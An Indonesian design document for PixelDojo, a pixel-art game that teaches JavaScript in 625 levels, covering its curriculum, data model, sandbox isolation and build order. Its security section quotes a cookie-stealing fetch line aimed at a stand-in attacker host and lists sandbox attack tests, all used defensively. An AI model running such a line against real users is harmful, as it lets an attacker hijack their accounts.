# Desain — PixelDojo

**Belajar JavaScript lewat game bertingkat, UI pixel art.**

Versi 2.0 · Menggantikan `PRD.md` versi 1.0 · Status: **menunggu persetujuan**

---

## 1. Kenapa dokumen ini ditulis ulang

`PRD.md` versi 1.0 ditulis **sebelum** pemilik proyek ditanya apa pun. Dokumen itu
menjanjikan 800 level dan 8 tingkatan tanpa dasar: pemilik belum pernah ditanya
siapa pemainnya, kenapa ia membuatnya, atau apa yang membuatnya bingung saat
belajar JavaScript.

Setelah percakapan, tiga hal berubah dan tidak bisa ditambal di dokumen lama:

1. **Pemilik adalah pemain pertama.** Ia sedang belajar JavaScript dan baru sampai
   tipe data. Level-level awal harus ditulis dari tempat itu, bukan dari tempat
   orang yang sudah lupa rasanya jadi pemula.
2. **Jumlahnya berubah dua kali**: 800 → ±190 → **625**. Yang terakhir sudah
   diputuskan pemilik (§3).
3. **Bentuk permainannya berubah**: keputusan pemilik adalah editor kode dengan
   target visual, **bukan** karakter bergerak seperti CodeCombat asli.

Dokumen lama disimpan sebagai catatan sejarah, bukan acuan.

---

## 2. Masalah yang dipecahkan

Pemilik proyek mencoba belajar JavaScript dari cheatsheet dan masih berhenti di
tipe data. Cheatsheet memberi **daftar** hal yang ada, bukan **urutan** hal yang
harus dikuasai lebih dulu. Orang bisa hafal 45 nomor cheatsheet tanpa pernah
bisa menulis satu program yang berjalan.

PixelDojo menutup jarak itu: **setiap level menguji satu keterampilan, dan
hasilnya bisa dilihat.**

### Bukan tujuan

- Bukan kursus video.
- Bukan editor kode profesional (tanpa terminal, npm, multi-berkas).
- Bukan tempat menjalankan proyek nyata — semua kode di sandbox sementara.
- Bukan platform berbagi kode. Tidak ada kode pengguna lain yang dijalankan.
- **Tidak memakai AI untuk menilai.** Penilaian deterministik dan bisa diuji.

---

## 3. Angka yang sudah diputuskan

| Hal | Nilai | Sumber keputusan |
|---|---|---|
| Bahasa | **JavaScript** (HTML & CSS menyusul) | Pemilik |
| Tingkatan | **25** | Pemilik |
| Level per tingkatan | **25** | Pemilik |
| **Total level** | **625** | Turunan aritmetika |
| Penilaian | Di browser | Pemilik |
| Progres | Akun Google + database | Pemilik |
| Sandbox | Ketat, tanpa jaringan | Pemilik |
| Bentuk | Editor kode + target visual | Pemilik |

### Apa yang berubah dari permintaan "dasar sampai mid"

Pemilik mula-mula meminta cakupan **dasar sampai menengah**. Dengan 25 tingkatan
× 25 level, cakupan itu tidak cukup: 28 topik unik dari cheatsheet tidak bisa
mengisi 625 level tanpa mengulang tiap topik ±22 kali.

Karena itu cakupan naik menjadi **lengkap sampai lanjut**:

| Materi | Di luar cheatsheet? |
|---|---|
| Variabel, tipe data, operator, kondisi, perulangan, fungsi, array, object | Tidak — ada di cheatsheet |
| DOM, event, async, fetch, error handling | Tidak — ada di cheatsheet |
| **`class`, modul, rekursi, `Map`/`Set`, spread/rest, destructuring, closure, debugging** | **Ya — ditambahkan** |

Ini keputusan yang diambil karena diminta, bukan yang disembunyikan.

---

## 4. Istilah

Hanya ada **dua** kata yang perlu dipegang:

| Istilah | Arti |
|---|---|
| **Tingkatan** | Topik besar. 1 = variabel, 25 = async. Ada **25**. |
| **Level** | Satu tantangan di dalam tingkatan. Ada **25 per tingkatan**. |

Tidak ada "bab" dan tidak ada "ujian akhir terpisah". Level 25 setiap tingkatan
berfungsi sebagai ujian.

---

## 5. Kurikulum lengkap — 25 tingkatan

Setiap tingkatan dipecah menjadi **4 tahap + 1 ujian**:

```
Level 1–6    : kenalan — satu konsep, satu baris kode
Level 7–12   : varian  — konsep sama, konteks berbeda
Level 13–18  : gabungan — dipakai bersama konsep tingkatan sebelumnya
Level 19–24  : masalah  — hasil akhir, bukan sekadar sintaks
Level 25     : UJIAN — tanpa petunjuk, menilai tingkatan itu secara utuh
```

**Aturan keras:** materi di "Reset tujuan" **dilarang muncul lagi** sebagai
materi di tingkatan setelahnya. Ia hanya boleh dipakai sebagai alat. Ini ditegakkan
tes otomatis (§11).

| # | Tingkatan | Tujuan akhir | Reset (tidak diajari lagi) | Tahap tambahan materi baru |
|---|---|---|---|---|
| 1 | Variabel | Membuat, menamai, mengganti isi variabel | — | — |
| 2 | Tipe data | String, number, boolean; kapan pakai mana | Variabel | — |
| 3 | Operator aritmatika | `+ - * / %`, urutan operasi | Tipe data | — |
| 4 | Operator pembanding | `=` vs `==` vs `===`, `!=`, `<`, `>` | Aritmatika | — |
| 5 | Operator logika | `&&`, `\|\|`, `!`; menggabung syarat | Pembanding | — |
| 6 | `if` / `else` dasar | Memilih satu dari dua jalan | Logika | — |
| 7 | `else if` | Tiga kemungkinan atau lebih | `if`/`else` | — |
| 8 | `switch` | Banyak pilihan, rapi | `else if` | — |
| 9 | `for` | Mengulang sejumlah pasti, penghitung `i` | Percabangan | — |
| 10 | `while` / `do...while` | Mengulang sampai syarat berhenti | `for` | — |
| 11 | Fungsi | Membuat, memanggil, urutan jalan | Perulangan | — |
| 12 | Parameter & argumen | Mengirim dan menerima nilai | Fungsi | — |
| 13 | `return` | Mengembalikan nilai; beda dengan `console.log` | Parameter | — |
| 14 | Scope & hoisting | Variabel di dalam vs di luar; `let`/`const`/`var` | `return` | **hoisting** |
| 15 | Array | Membuat, indeks, `.length` | Scope | — |
| 16 | Array: ubah ukuran | `push`, `pop`, `shift`, `unshift` | Array dasar | — |
| 17 | `for...of` / `for...in` | Mengulang isi array dan kunci objek | Method penambah | **`for...in`** |
| 18 | `map` / `filter` | Mengubah dan menyaring tanpa `for` | `for...of` | — |
| 19 | `find` / `some` / `every` | Pertanyaan tentang isi array | `map`/`filter` | **`some`, `every`** |
| 20 | `reduce` / `sort` | Meringkas dan mengurutkan | Pencarian | **`reduce`, `sort`** |
| 21 | Object | Properri, titik vs kurung, object bersarang | Array method | — |
| 22 | Object: method | `Object.keys/values/entries`, method di objek | Object dasar | — |
| 23 | `class` | Constructor, method, `this` | Object method | **`class`, `this`** |
| 24 | Closure & rekursi | Fungsi yang mengingat; fungsi yang memanggil diri | `class` | **closure, rekursi** |
| 25 | Async | Promise, `async`/`await`, `fetch` (data tiruan) | Closure | **Promise, async** |

### Catatan jujur soal tabel ini

Tingkat 1–22 mengikuti cheatsheet pemilik setelah 7 pengulangannya digabung.
**Tingkat 23–25 (75 level) tidak ada di cheatsheet** dan harus ditulis dari nol.
Ini bagian yang paling berisiko ditunda — dan karena itu §12 menempatkannya
paling akhir dalam urutan pengerjaan.

**Yang tetap dikeluarkan:** modul `import`/`export` (sandbox satu berkas),
`Map`/`Set` (tidak cukup penting untuk 25 level), `localStorage` (tidak
mengajarkan konsep baru setelah DOM).

---

## 6. Bentuk satu level

### Layar

```
┌──────────────────────────────┬────────────────────────────┐
│  TINGKAT 1 · LEVEL 3         │   TARGET                   │
│  ────────────────────────    │  ┌──────────────────────┐  │
│  Buat variabel `skor`        │  │                      │  │
│  berisi 100, lalu            │  │   [gambar target]    │  │
│  tampilkan.                  │  │                      │  │
│                              │  └──────────────────────┘  │
│  ┌────────────────────────┐  │                            │
│  │ let skor = ▊           │  │   HASILMU                  │
│  │ console.log(skor)      │  │  ┌──────────────────────┐  │
│  └────────────────────────┘  │  │                      │  │
│  [JALANKAN] [PERIKSA] [?]    │  │   [hasil kode]       │  │
│                              │  └──────────────────────┘  │
└──────────────────────────────┴────────────────────────────┘
```

### Prinsip penilaian

**Pemeriksa membaca HASIL, bukan kode.** "Buat kotak biru" lulus dengan
`style="background:blue"` maupun `classList.add('biru')`. Yang dinilai hasilnya.

Pengecualian yang disengaja: level yang memang menguji sintaks (mis. `let` vs
`const` di Tingkat 1) memeriksa pola kode. Level seperti itu ditandai
`periksaKode: true` dan jumlahnya dibatasi **≤3 per tingkatan**.

### Pesan gagal

Selalu spesifik. Bukan "belum tepat", tapi:

> "Variabelnya bernama `skor` — benar. Tapi isinya `90`, seharusnya `100`."

Ini bukan hiasan. Pemain yang tidak tahu apa yang salah akan berhenti.

### Petunjuk

3 tingkat per level, tidak mengurangi XP:
1. Menunjuk baris yang salah.
2. Menyebut konsep yang dibutuhkan.
3. Hampir memberi jawaban (tanpa menyalin penuh).

---

## 7. Arsitektur

### 7.1 Bahasa: TypeScript, bukan Rust

Pemilik menyebut Rust karena ingin "cepat". Ini dijawab terus terang:

**Rust tidak bisa menjadi backend di Vercel.** Vercel menjalankan Node.js dan
Serverless Functions JavaScript/TypeScript. Rust hanya bisa hadir sebagai
WebAssembly di browser — dan di sana ia tidak mempercepat apa pun untuk
pekerjaan aplikasi ini.

Beban kerja sebenarnya:

| Pekerjaan | Lokasi | Berat |
|---|---|---|
| Menjalankan kode pemain | Browser pemain | puluhan baris |
| Memeriksa hasil | Browser pemain | beberapa perbandingan |
| Memuat level | Server | satu baca |
| Menyimpan progres | Server | satu tulis |

Tidak ada yang butuh Rust. Yang butuh perhatian adalah **keamanan sandbox**, dan
itu dicapai lewat desain.

### 7.2 Tumpukan

| Lapisan | Pilihan | Alasan |
|---|---|---|
| Kerangka | Next.js 16 + TypeScript | Deploy Vercel gratis; sama seperti LaprakGen |
| Gaya | Tailwind CSS | Cepat, konsisten |
| Database | PostgreSQL Neon (free) | 0,5 GB gratis |
| ORM | Prisma 7 | Sama seperti LaprakGen |
| Auth | Auth.js v5 + Google | Sudah terbukti jalan di LaprakGen |
| Sandbox | `<iframe sandbox="allow-scripts">` + Web Worker | Isolasi ganda (§8) |
| Editor | CodeMirror 6 | Ringan, sorot JS, gratis |

**Tidak dipakai:** Docker, Redis, layanan berbayar.

### 7.3 Model data

```prisma
model User {
  id              String    @id @default(cuid())
  email           String    @unique
  name            String?
  image           String?
  tingkatanDibuka Int       @default(1)   // tertinggi yang terbuka
  xp              Int       @default(0)
  progres         Progres[]
}

model Progres {
  id         String   @id @default(cuid())
  userId     String
  levelId    String
  selesaiPada DateTime @default(now())
  user       User     @relation(fields: [userId], references: [id], onDelete: Cascade)
  level      Level    @relation(fields: [levelId], references: [id])
  @@unique([userId, levelId])   // tidak bisa dinilai dua kali
}

model Level {
  id          String  @id @default(cuid())
  tingkatan   Int                        // 1..25
  nomor       Int                        // 1..25
  judul       String
  instruksi   String
  kodeAwal    String
  solusiAcuan String                     // WAJIB: dipakai tes §11
  konsep      String[]                   // untuk cek batas tingkatan
  pemeriksa   Json                       // data, bukan kode bebas
  periksaKode Boolean @default(false)
  petunjuk    String[]                   // tepat 3
  xp          Int     @default(10)
  @@unique([tingkatan, nomor])
}
```

`pemeriksa` disimpan sebagai **data**, bukan kode:

```json
{ "tipe": "nilai", "harapan": "100" }
{ "tipe": "dom", "selektor": "#kotak", "harapan": { "warna": "biru", "lebar": 100 } }
{ "tipe": "console", "urutan": ["3", "5", "7"] }
```

Alasan: pemeriksa berbentuk data bisa **ditinjau dan diuji** tanpa menjalankan
apa pun, dan tidak bisa menyelundupkan kode berbahaya ke server.

### 7.4 Rute

| Rute | Isi |
|---|---|
| `/` | Pembuka pixel art |
| `/tingkat` | Daftar 25 tingkatan + status |
| `/tingkat/[n]` | 25 level di tingkatan itu |
| `/level/[id]` | Editor + target + pemeriksa |
| `/profil` | XP, tingkatan, progres |

---

## 8. Keamanan sandbox — bagian paling kritis

Kode pemain berjalan di **halaman yang sama** dengan sesi login. Tanpa isolasi,
baris ini cukup untuk mencuri akun:

```js
fetch("https://situs-penyerang.com/?c=" + document.cookie);
```

### Empat lapis

| Lapis | Cara | Mencegah |
|---|---|---|
| 1 | `<iframe sandbox="allow-scripts">` **tanpa** `allow-same-origin` | Akses cookie, localStorage, DOM induk |
| 2 | Kode di **Web Worker** | Halaman membeku saat loop tak berujung |
| 3 | CSP `connect-src 'none'` di dalam iframe | Mengirim data keluar |
| 4 | Batas waktu **3 detik**, worker dimatikan paksa | Loop tak berujung |

Lapis 1 adalah kuncinya: tanpa `allow-same-origin`, iframe mendapat origin unik
dan tidak bisa membaca apa pun milik aplikasi induk.

### Tes serangan yang WAJIB lulus

| Serangan | Harapan |
|---|---|
| `document.cookie` | gagal, tidak merusak apa pun |
| `fetch("https://luar.com")` | diblokir |
| `while(true){}` | mati setelah 3 detik, UI tetap hidup |
| `parent.document` | ditolak |

**Tahap 1 dikerjakan sebelum tahap lain.** Tanpa sandbox yang aman, 625 level
di atasnya tidak layak dibangun.

---

## 9. UI pixel art

1. Tidak ada satu layar pun berupa halaman web biasa.
2. Maskot hadir dan bisa diklik di setiap layar.
3. Font pixel, `image-rendering: pixelated`, palet 8–12 warna kontras tinggi.
4. Umpan balik visual < 100 ms untuk setiap tombol.

Layar wajib: pembuka, pilih bahasa (HTML/CSS berlabel "segera hadir" — jujur,
bukan disembunyikan), peta tingkatan, peta level, level, berhasil, gagal,
ujian tingkatan selesai, profil.

---

## 10. Progres & auth

| Keadaan | Perilaku |
|---|---|
| Belum login | Progres di localStorage; Level 1–5 bisa dimainkan |
| Login Google | Progres browser **diunggah** ke akun, lalu dihapus dari browser |
| Sudah login | Progres dari database; bisa dilanjutkan di perangkat lain |

**Keputusan:** progres tanpa login **dipindahkan**, bukan dibuang. Membuangnya
berarti menghukum pemain karena mau mendaftar.

Login **ditawarkan setelah** Level 5 selesai, bukan dipaksakan di depan.

---

## 11. Pagar kualitas level

Setiap level harus lulus **lima** tes sebelum masuk database:

| # | Tes | Gagal berarti |
|---|---|---|
| 1 | `solusiAcuan` lulus `pemeriksa` | Pemeriksanya salah, bukan pemainnya |
| 2 | 3 jawaban keliru yang wajar **gagal** | Pemeriksa terlalu longgar |
| 3 | Setiap konsep di level ada di daftar tingkatan itu | Materi melompat |
| 4 | Isi "Reset tujuan" tidak muncul sebagai materi | Mengulang |
| 5 | `petunjuk` tepat 3 dan tidak kosong | Petunjuk tidak berguna |

Tes 1 dan 2 adalah yang paling penting. Tanpa keduanya, 625 level bisa saja
semuanya salah nilai dan tidak ada yang menyadarinya.

---

## 12. Urutan pengerjaan

| Tahap | Isi | Selesai bila |
|---|---|---|
| 0 | Kerangka Next.js, pixel art dasar, deploy Vercel | Halaman pembuka tampil di domain |
| 1 | **Sandbox + pemeriksa + 4 tes serangan** | 4/4 tes §8 lulus |
| 2 | Editor + panel target + alur level | Satu level bisa dimainkan ujung ke ujung |
| 3 | Tingkat 1–4 (100 level) + pagar §11 | Semua level lulus 5 tes |
| 4 | Progres, XP, login, unggah progres browser | Progres bertahan ganti perangkat |
| 5 | Tingkat 5–12 (200 level) | — |
| 6 | Tingkat 13–22 (250 level) | — |
| 7 | Tingkat 23–25 (75 level) — **ditulis dari nol** | — |

**Tingkat 23–25 ditaruh paling akhir dengan sengaja.** Itu satu-satunya bagian
yang tidak bersumber dari cheatsheet pemilik, jadi paling mungkin tertunda. Kalau
proyek berhenti di Tingkat 22, aplikasinya tetap utuh dan bisa dipakai.

---

## 13. Pola penulisan level (agar 625 level mungkin)

Menulis 625 level satu per satu = **±150 jam**. Itu tidak realistis untuk satu
orang yang sedang belajar.

**Resep:** satu level ditulis sebagai pola berparameter, lalu direplikasi.

```
Resep: "hitung dan tampilkan"
Parameter: { namaVariabel, angkaAwal, angkaAkhir, operasi }
Contoh hasil: 6 level berbeda dengan konteks berbeda
```

Target: **±90 resep × 7 variasi = 625 level.**

Yang ditinjau manusia adalah **resepnya** (±90), bukan 625 level. Kualitas tetap
terjaga karena yang berbeda antar-variasi hanya angka dan nama.

---

## 14. Risiko

| Risiko | Dampak | Penanganan |
|---|---|---|
| **Sandbox bocor** | Akun pemain diambil alih | 4 lapis §8 + tes serangan |
| **Pemeriksa salah nilai** | Pemain frustrasi, kepercayaan hilang | Pagar §11 tes 1 & 2 |
| **625 level tidak selesai** | Janji tidak ditepati | Urutan §12; berhenti di 22 pun tetap utuh |
| **Tingkat 23–25 tidak ada sumbernya** | Ditulis dari nol, paling lambat | Ditaruh terakhir, disadari sejak awal |
| **Materi diulang tanpa sadar** | Pemain bosan | Pagar §11 tes 3 & 4 |
| **Batas waktu Vercel** | Halaman gagal saat ramai | Penilaian di browser; server hanya baca/tulis baris |

---

## 15. Yang saya putuskan sendiri (boleh dibantah)

| Keputusan | Alasan |
|---|---|
| Nama **PixelDojo** | Usulan; mudah diganti, hanya muncul di UI dan `<title>` |
| 4 tahap + 1 ujian per tingkatan | Membuat 25 level bertingkat nyata, bukan 25 variasi |
| `periksaKode` maksimal 3 per tingkatan | Mencegah aplikasi jadi kuis hafalan sintaks |
| Login ditawarkan setelah Level 5 | Pemain merasakan berhasil dulu |
| Progres browser diunggah saat login | Tidak menghukum pemain yang mendaftar |
| Modul/`Map`/`Set` dikeluarkan | Tidak cukup penting untuk 25 level; sandbox satu berkas |
| Tingkat 23–25 paling akhir | Bukan dari cheatsheet; paling berisiko |

---

## 16. Di luar cakupan

- HTML dan CSS (menyusul setelah JavaScript utuh)
- Level buatan pengguna
- Menjalankan kode pengguna lain
- AI sebagai penilai
- Papan peringkat, lencana, pembayaran
- Aplikasi seluler native

---

## 17. Pertanyaan terbuka

1. **Nama aplikasi** — "PixelDojo" hanya usulan.
2. **Bahasa antarmuka** — dokumen ini mengasumsikan Indonesia seluruhnya.
